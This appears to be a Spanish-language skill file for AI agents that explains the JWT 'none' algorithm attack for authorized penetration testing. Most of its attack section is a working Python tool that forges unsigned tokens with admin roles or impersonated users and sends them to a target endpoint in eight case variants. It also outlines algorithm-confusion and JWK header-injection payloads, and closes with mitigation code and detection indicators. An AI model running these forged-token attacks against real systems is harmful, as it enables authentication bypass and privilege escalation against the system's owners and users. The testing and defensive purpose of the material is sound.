---
name: realizacion-ataque-algoritmo-none-jwt
description: Ejecuta y prueba el ataque del algoritmo none en JWT, elaborando tokens
  con el encabezado alg establecido en none usando PyJWT y un proxy de interceptación
  (Burp Suite/mitmproxy) para omitir la verificación de firma y falsificar reclamos
  arbitrarios. Úsalo durante pruebas de penetración autorizadas o evaluaciones de
  seguridad de aplicaciones que utilicen JWT para autenticación o autorización, a fin
  de validar que el servidor rechaza tokens sin firmar.
domain: cybersecurity
subdomain: api-security
tags:
- jwt
- algoritmo-none
- evasion-de-autenticacion
- manipulacion-de-tokens
- evasion-de-firma
- pruebas-de-penetracion
- owasp
- seguridad-web
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1552.001
- T1027
- T1070
---

# Realización de Ataque de Algoritmo None en JWT

## Descripción General

El ataque de algoritmo `none` en JWT explota una vulnerabilidad en las bibliotecas de JSON Web Token que aceptan tokens con el encabezado `alg` establecido en `none`, omitiendo de forma efectiva la verificación de la firma. Cuando un servidor procesa un JWT con `"alg": "none"`, trata el token como válido sin comprobar ninguna firma criptográfica, lo que permite a los atacantes falsificar tokens con reclamos arbitrarios, como privilegios escalados, usuarios suplantados o tiempos de expiración extendidos. Esta vulnerabilidad fue divulgada inicialmente por Tim McLean en 2015 y ha afectado a múltiples bibliotecas JWT en distintos lenguajes.

## Cuándo Usar

- Al realizar evaluaciones de seguridad que impliquen el ataque de algoritmo none en JWT
- Al seguir procedimientos de respuesta a incidentes para eventos de seguridad relacionados
- Al realizar pruebas de seguridad o actividades de auditoría programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos Previos

- Aplicación objetivo que utilice JWT para autenticación o autorización
- Capacidad para interceptar y modificar solicitudes HTTP (Burp Suite, mitmproxy)
- Python 3.8+ con la biblioteca PyJWT para la elaboración de tokens
- Comprensión de la estructura de un JWT (`Header.Payload.Signature`)
- Autorización para realizar pruebas de seguridad en el objetivo

> **Aviso Legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de tu propiedad o para los que no tengas permiso por escrito para probar es ilegal y puede infringir las leyes sobre delitos informáticos.

## Estructura de un JWT

Un JWT consta de tres partes codificadas en Base64URL separadas por puntos:

```
Header.Payload.Signature

eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.    # Header
eyJzdWIiOiIxMjM0IiwibmFtZSI6IkpvaG4ifQ.    # Payload
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c  # Signature
```

## Metodología de Ataque

### Paso 1: Capturar un JWT Válido

Intercepta un JWT legítimo de la aplicación objetivo usando Burp Suite o las herramientas de desarrollador del navegador:

```
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwicm9sZSI6InVzZXIiLCJpYXQiOjE1MTYyMzkwMjJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

### Paso 2: Decodificar y Analizar el Token

```python
import base64
import json

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwicm9sZSI6InVzZXIiLCJpYXQiOjE1MTYyMzkwMjJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"

parts = token.split('.')

# Decode header
header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
print(f"Header: {header}")
# Output: {'alg': 'HS256', 'typ': 'JWT'}

# Decode payload
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
print(f"Payload: {payload}")
# Output: {'sub': '1234567890', 'name': 'John Doe', 'role': 'user', 'iat': 1516239022}
```

### Paso 3: Elaborar un Token Falsificado con el Algoritmo None

```python
#!/usr/bin/env python3
"""JWT None Algorithm Attack Tool

Crafts JWT tokens with the 'none' algorithm to test for
signature verification bypass vulnerabilities.
"""

import base64
import json
import requests
import sys
from typing import Optional

class JWTNoneAttack:
    # All known variations of the 'none' algorithm value
    NONE_VARIANTS = [
        "none",
        "None",
        "NONE",
        "nOnE",
        "noNe",
        "NoNe",
        "nONE",
        "nonE",
    ]

    def __init__(self, target_url: str, original_token: str):
        self.target_url = target_url
        self.original_token = original_token
        self.original_header, self.original_payload = self._decode_token(original_token)

    def _base64url_encode(self, data: bytes) -> str:
        """Base64URL encode without padding."""
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode('utf-8')

    def _base64url_decode(self, data: str) -> bytes:
        """Base64URL decode with padding restoration."""
        padding = 4 - len(data) % 4
        if padding != 4:
            data += '=' * padding
        return base64.urlsafe_b64decode(data)

    def _decode_token(self, token: str) -> tuple:
        """Decode JWT header and payload."""
        parts = token.split('.')
        header = json.loads(self._base64url_decode(parts[0]))
        payload = json.loads(self._base64url_decode(parts[1]))
        return header, payload

    def craft_none_token(self, modified_payload: dict,
                          alg_variant: str = "none") -> str:
        """Craft a JWT with the none algorithm and modified payload."""
        # Create header with none algorithm
        header = {"alg": alg_variant, "typ": "JWT"}
        header_encoded = self._base64url_encode(json.dumps(header).encode())

        # Encode modified payload
        payload_encoded = self._base64url_encode(json.dumps(modified_payload).encode())

        # Token with empty signature (just trailing dot)
        return f"{header_encoded}.{payload_encoded}."

    def craft_privilege_escalation(self, role_field: str = "role",
                                     admin_value: str = "admin") -> list:
        """Create tokens with escalated privileges using all none variants."""
        tokens = []
        modified_payload = dict(self.original_payload)
        modified_payload[role_field] = admin_value

        for variant in self.NONE_VARIANTS:
            token = self.craft_none_token(modified_payload, variant)
            tokens.append({"variant": variant, "token": token})

        return tokens

    def craft_user_impersonation(self, target_user_id: str,
                                   user_field: str = "sub") -> str:
        """Create a token impersonating another user."""
        modified_payload = dict(self.original_payload)
        modified_payload[user_field] = target_user_id
        return self.craft_none_token(modified_payload)

    def test_none_variants(self, endpoint: str = "/api/profile",
                            headers: Optional[dict] = None) -> list:
        """Test all none algorithm variants against the target."""
        results = []
        base_headers = headers or {}

        for variant in self.NONE_VARIANTS:
            modified_payload = dict(self.original_payload)
            modified_payload["role"] = "admin"
            token = self.craft_none_token(modified_payload, variant)

            test_headers = dict(base_headers)
            test_headers["Authorization"] = f"Bearer {token}"

            try:
                response = requests.get(
                    f"{self.target_url}{endpoint}",
                    headers=test_headers,
                    timeout=10
                )
                result = {
                    "variant": variant,
                    "status_code": response.status_code,
                    "accepted": response.status_code == 200,
                    "response_length": len(response.content),
                }
                results.append(result)

                if response.status_code == 200:
                    print(f"  [VULNERABLE] alg='{variant}' -> {response.status_code}")
                else:
                    print(f"  [SAFE] alg='{variant}' -> {response.status_code}")

            except requests.exceptions.RequestException as e:
                results.append({
                    "variant": variant,
                    "status_code": 0,
                    "accepted": False,
                    "error": str(e)
                })

        return results

    def test_empty_signature_variants(self) -> list:
        """Test different empty signature formats."""
        modified_payload = dict(self.original_payload)
        modified_payload["role"] = "admin"
        header = {"alg": "none", "typ": "JWT"}

        header_encoded = self._base64url_encode(json.dumps(header).encode())
        payload_encoded = self._base64url_encode(json.dumps(modified_payload).encode())

        # Different signature formats
        variants = [
            f"{header_encoded}.{payload_encoded}.",      # Empty signature with trailing dot
            f"{header_encoded}.{payload_encoded}",       # No trailing dot
            f"{header_encoded}.{payload_encoded}.AA==",  # Minimal base64 signature
        ]

        results = []
        for token in variants:
            results.append({"token_format": token[-20:], "token": token})

        return results


def main():
    if len(sys.argv) < 3:
        print("Usage: python jwt_none_attack.py <target_url> <original_token>")
        print("Example: python jwt_none_attack.py https://api.example.com eyJhbG...")
        sys.exit(1)

    target_url = sys.argv[1]
    original_token = sys.argv[2]

    attacker = JWTNoneAttack(target_url, original_token)

    print(f"\nOriginal Token Header: {attacker.original_header}")
    print(f"Original Token Payload: {attacker.original_payload}")

    print(f"\n{'='*60}")
    print("Testing None Algorithm Variants")
    print(f"{'='*60}")
    results = attacker.test_none_variants()

    vulnerable = [r for r in results if r.get("accepted")]
    if vulnerable:
        print(f"\n[!] VULNERABLE: {len(vulnerable)} variant(s) accepted!")
        print("[!] The server does not properly validate JWT signatures")
    else:
        print(f"\n[+] SECURE: All none algorithm variants were rejected")


if __name__ == "__main__":
    main()
```

### Paso 4: Variantes Adicionales de Ataque a JWT

**Confusión de Algoritmo (RS256 a HS256):**
Si el servidor utiliza RS256 (asimétrico), un atacante que conozca la clave pública puede:
1. Cambiar `alg` a `HS256`
2. Firmar el token usando la clave pública como secreto HMAC
3. El servidor podría verificar la firma utilizando su clave pública como clave HMAC

**Inyección de Encabezado JWK (CVE-2018-0114):**
```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "n": "<attacker-controlled-key>",
    "e": "AQAB"
  }
}
```

## Estrategias de Mitigación

```python
# Secure JWT verification - always specify allowed algorithms
import jwt

def verify_token_secure(token: str, secret_key: str) -> dict:
    """Verify JWT with explicit algorithm allowlist."""
    try:
        payload = jwt.decode(
            token,
            secret_key,
            algorithms=["HS256"],  # CRITICAL: Explicit allowlist
            options={
                "require": ["exp", "iat", "sub"],  # Required claims
                "verify_exp": True,
                "verify_iat": True,
            }
        )
        return payload
    except jwt.InvalidAlgorithmError:
        raise ValueError("Invalid token algorithm")
    except jwt.ExpiredSignatureError:
        raise ValueError("Token expired")
    except jwt.InvalidTokenError:
        raise ValueError("Invalid token")
```

## Indicadores de Detección

- Tokens JWT con `"alg": "none"` (o variaciones de mayúsculas/minúsculas) en los registros del servidor
- Tokens con segmentos de firma vacíos o faltantes
- Cambio repentino en el campo `algorithm` respecto a los patrones normales
- Tokens con reclamos modificados (escalada de privilegios) procedentes de la misma sesión
- Encabezado `Authorization` que contiene tokens con solo dos segmentos Base64

## Referencias

- OWASP JWT Testing Guide: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/10-Testing_JSON_Web_Tokens
- Auth0 JWT Vulnerability Disclosure: https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/
- PortSwigger JWT None Algorithm: https://portswigger.net/kb/issues/00200901_jwt-none-algorithm-supported
- HackTricks JWT Vulnerabilities: https://book.hacktricks.xyz/pentesting-web/hacking-jwt-json-web-tokens
- Invicti JWT Signature Bypass: https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/jwt-signature-bypass-via-none-algorithm
